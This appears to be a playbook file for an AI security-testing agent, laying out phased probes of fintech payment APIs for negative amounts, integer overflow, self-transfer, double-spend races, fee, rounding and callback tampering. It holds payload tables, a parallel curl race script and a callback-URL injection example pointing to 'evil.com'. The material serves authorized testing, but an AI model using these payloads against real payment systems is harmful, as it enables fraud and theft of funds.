---
name: fintech-payment-logic
description: "Test fintech payment and transaction business logic for amount manipulation, double-spending, self-transfer, overflow, negative values, decimal abuse, and balance inconsistency through bounded non-destructive probes."
---

## When to use

- The target is a fintech, wallet, or payment API with endpoints that create, modify, or query monetary transactions.
- Two test accounts are available for cross-account transfer testing.
- Authorization covers payment endpoint probing with test/sandbox amounts.
- You need to test beyond generic business logic — specifically financial amount handling, balance integrity, and transaction state.

## Inputs

| Input | Detail |
|---|---|
| Auth credentials | Two test account tokens (Account A and Account B) |
| Payment endpoints | POST endpoints for transfers, payments, top-ups, withdrawals |
| Balance endpoint | GET endpoint returning current account balance |
| Transaction list | GET endpoint listing recent transactions |
| Recording proxy | All requests through `curl --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem --proxy http://127.0.0.1:8788` |

## Procedure

### Phase 1 — Discover payment surfaces

1. Fetch the OpenAPI spec or enumerate endpoints for payment/transfer/topup/withdraw/send operations.
2. For each endpoint, capture a baseline request-response showing the expected parameter schema.
3. Record the current balance of Account A before any tests via the balance endpoint.

### Phase 2 — Amount manipulation

Test each payment/transfer endpoint with these payloads (one at a time, all through recording proxy):

1. **Negative amount**: `{"amount": -100}` — Does it credit instead of debit?
2. **Zero amount**: `{"amount": 0}` — Is it accepted? Does it create a phantom transaction?
3. **Fractional abuse**: `{"amount": 0.001}`, `{"amount": 0.0000001}` — Sub-unit precision handling.
4. **Integer overflow**: `{"amount": 99999999999999}`, `{"amount": 9223372036854775807}` — Max int64.
5. **Negative overflow**: `{"amount": -9223372036854775808}` — Min int64.
6. **String amount**: `{"amount": "100"}` — Type coercion.
7. **Scientific notation**: `{"amount": 1e10}` — Exponential bypass.
8. **NaN/Infinity**: `{"amount": "NaN"}`, `{"amount": "Infinity"}` — Special float values.

For each, record: HTTP status, response body, and whether the balance actually changed.

### Phase 3 — Self-transfer

1. Attempt to transfer from Account A to Account A (same esewa_id as sender and receiver).
2. Check if balance doubles, stays same, or errors.
3. If accepted, run 3 sequential self-transfers and check balance consistency.

### Phase 4 — Race condition on balance

1. Prepare two identical transfer/payment requests from Account A.
2. Send them concurrently (within 100ms) using background curl processes.
3. Check if both succeed — indicating a double-spend / TOCTOU vulnerability.
4. Verify final balance matches expected (starting - 2x amount, or starting - 1x if one was rejected).

### Phase 5 — Currency and parameter tampering

1. If a currency field exists, try changing it: `{"currency": "USD"}` on a NPR endpoint.
2. If a merchant_id or recipient field exists, swap it to a controlled value.
3. If a transaction_id or reference field exists, replay a completed transaction ID.

### Phase 6 — Balance verification

1. After all tests, query Account A balance again.
2. Compare with pre-test balance — any unexplained difference is a finding.
3. Query transaction history and verify each test transaction appears correctly (or was properly rejected).

## Evidence requirements

- Every test request must go through the recording proxy.
- Record the balance before and after each test category.
- For any successful manipulation, repeat once to confirm reproducibility.
- Max 5 requests/second, stay within test account sandbox limits.

## What to report

- **Critical**: Negative amount accepted and credits account, double-spend via race condition, self-transfer balance inflation.
- **High**: Integer overflow causes unexpected balance change, completed transaction replay accepted.
- **Medium**: Zero-amount transaction created, type coercion changes behavior, missing server-side validation.
- **Low**: Excessive decimal precision accepted without rounding, informative error messages revealing internal logic.

### Phase 7 — Fee and commission manipulation

1. If the API calculates fees/commissions, capture the normal fee for a standard transaction.
2. Attempt to override the fee: `{"fee": 0}`, `{"commission": 0}`, `{"service_charge": -10}`.
3. Attempt to set a negative fee that credits the sender.
4. If a discount or promo code parameter exists, test injection: `{"promo": "100_PERCENT_OFF"}`.
5. Test if the server recalculates fees server-side or trusts client-submitted fee values.
6. Check if fee calculation is consistent across different payment methods for the same amount.

### Phase 8 — Rounding and precision attacks (Salami slicing)

1. Send transactions with amounts designed to exploit rounding:
   - `{"amount": 0.005}` — does it round up or down? Who gets the fraction?
   - `{"amount": 0.994}` and `{"amount": 0.995}` — check rounding boundary.
2. If the system rounds down, test if many small sub-unit transactions accumulate fractions.
3. Check if the balance shows more decimal places than the transaction allows.
4. Test cross-currency conversion rounding: if applicable, convert NPR→USD→NPR and check for rounding gain.
5. Document the precision handling: does the API use integer cents, floating point, or decimal type?

### Phase 9 — Transaction state manipulation

1. Initiate a transaction but do not complete it (if multi-step). Check if the reserved amount is released.
2. Attempt to cancel a completed transaction by replaying the cancellation endpoint.
3. Check if a failed transaction can be retried with the same reference ID.
4. Test if modifying the transaction status field in the request body changes the outcome: `{"status": "completed"}`.
5. If webhooks or callbacks confirm transactions, test callback replay and callback URL manipulation.

## Advanced Techniques

### Extended amount manipulation payloads

| Payload | Purpose | Expected vulnerable behavior |
|---|---|---|
| `{"amount": -100}` | Negative amount | Credits sender instead of debiting |
| `{"amount": 0}` | Zero amount | Creates phantom transaction or bypasses minimum |
| `{"amount": 0.001}` | Sub-unit precision | Rounds to 0 but transaction processes |
| `{"amount": 0.0000001}` | Extreme precision | Floating-point truncation to 0 |
| `{"amount": 99999999999}` | Large integer | Overflow or underflow on 32-bit systems |
| `{"amount": 9223372036854775807}` | Int64 max | Signed integer overflow |
| `{"amount": 9223372036854775808}` | Int64 max + 1 | Wraps to negative on signed int |
| `{"amount": "0e1"}` | PHP type juggling | Evaluates to 0 in loose comparison |
| `{"amount": "1e10"}` | Scientific notation | Bypasses regex validation, processes as 10 billion |
| `{"amount": "0x64"}` | Hex notation | May parse as 100 in some languages |
| `{"amount": "100\u0000"}` | Null byte | Truncates validation but full value used |
| `{"amount": ""}` | Empty string | Type coercion to 0 |
| `{"amount": true}` | Boolean | Coerces to 1 in some languages |
| `{"amount": [100]}` | Array | Type confusion |
| `{"amount": {"value": 100}}` | Object | Nested value bypass |

### Callback/webhook forgery

When the payment flow uses server-to-server callbacks to confirm transactions:

1. **Callback URL injection**: Replace the callback URL with an attacker-controlled endpoint:
   ```json
   {"callback_url": "https://evil.com/callback", "amount": 100}
   ```
2. **Callback replay**: Capture a successful callback, replay it for a different transaction.
3. **Callback signature bypass**: If HMAC-signed, test with empty signature, `signature=`, or truncated hash.
4. **Callback race**: Send the callback before the payment gateway does — if the app processes whichever arrives first.
5. **Callback parameter tampering**: Modify amount, status, or transaction_id in the callback body.
6. **HTTP vs HTTPS downgrade**: Change `callback_url` from HTTPS to HTTP to intercept the notification.

### Mid-flow parameter swap

For multi-step payment flows (init → confirm → complete):

```
Step 1: POST /payment/init   {"amount": 10, "recipient": "merchant_A"}  → token: abc123
Step 2: POST /payment/confirm {"token": "abc123", "amount": 10000, "recipient": "attacker_account"}
```

Test changing each parameter between steps:
- Amount increase between init and confirm
- Recipient swap between init and confirm  
- Currency change between init and confirm
- Fee removal between init and confirm

### Race condition patterns

```bash
# Parallel transfer to exceed balance (Account A has balance 1000)
for i in $(seq 1 5); do
  curl -sS --proxy http://127.0.0.1:8788 \
    --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
    -X POST "https://TARGET/api/payment/transfer" \
    -H "Authorization: Bearer TOKEN_A" \
    -H "Content-Type: application/json" \
    -d '{"amount": 500, "recipient": "ACCOUNT_B"}' &
done
wait
# Check: Did multiple 500-unit transfers succeed on a 1000-unit balance?
```

Race condition targets:
- Balance deduction (double-spend)
- Coupon/voucher redemption (double-use)
- Reward/cashback credit (double-credit)
- Refund processing (double-refund)

### Cashback and reward manipulation

1. Test if cashback percentage is client-controlled: `{"cashback_percent": 100}`.
2. Test if reward points can be assigned to a different account.
3. Test if completing and immediately canceling a purchase still grants cashback.
4. Test minimum purchase threshold bypass: pay exactly the threshold amount, get cashback, then partial refund below threshold.

### Severity assessment

| Finding | Severity | Condition |
|---|---|---|
| Negative amount credits sender | Critical | Actual balance increase confirmed |
| Race condition double-spend | Critical | Balance goes negative or duplicate transfer succeeds |
| Mid-flow amount increase | Critical | Higher amount charged to victim/merchant |
| Callback forgery accepted | Critical | Attacker confirms arbitrary transactions |
| Self-transfer balance inflation | Critical | Balance increases via self-transfer loop |
| Fee override to zero | High | Service fees bypassed entirely |
| Integer overflow changes amount | High | Transaction processed with incorrect amount |
| Decimal precision rounding abuse | Medium | Exploitable for salami-slicing at scale |
| Type coercion changes behavior | Medium | Different amount processed than displayed |
| Zero-amount transaction created | Low | No financial impact but state pollution |
